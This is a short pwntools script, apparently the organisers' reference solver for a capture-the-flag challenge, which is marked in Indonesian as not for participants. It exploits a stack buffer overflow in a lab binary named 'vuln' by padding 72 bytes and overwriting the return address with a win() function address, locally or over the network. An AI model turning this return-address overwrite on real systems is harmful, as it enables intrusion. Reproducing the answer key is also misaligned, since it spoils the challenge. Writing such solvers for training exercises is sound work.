#!/usr/bin/env python3
# Solver reference (untuk panitia, jangan dikasih ke peserta)
#
# Usage:
#   Local test : python3 solve.py
#   Remote     : python3 solve.py HOST PORT

from pwn import *
import sys

context.arch = 'amd64'
context.log_level = 'info'

WIN_ADDR = 0x4011a6  # alamat fungsi win(), ambil dari: nm vuln | grep win

if len(sys.argv) >= 3:
    p = remote(sys.argv[1], int(sys.argv[2]))
else:
    p = process("./vuln")

offset = 72  # buffer[64] + saved rbp (8 byte), no canary, no PIE
payload = b"A" * offset + p64(WIN_ADDR)

p.recvuntil(b"Tell me something: ")
p.send(payload)

print(p.recvall(timeout=5).decode(errors="replace"))
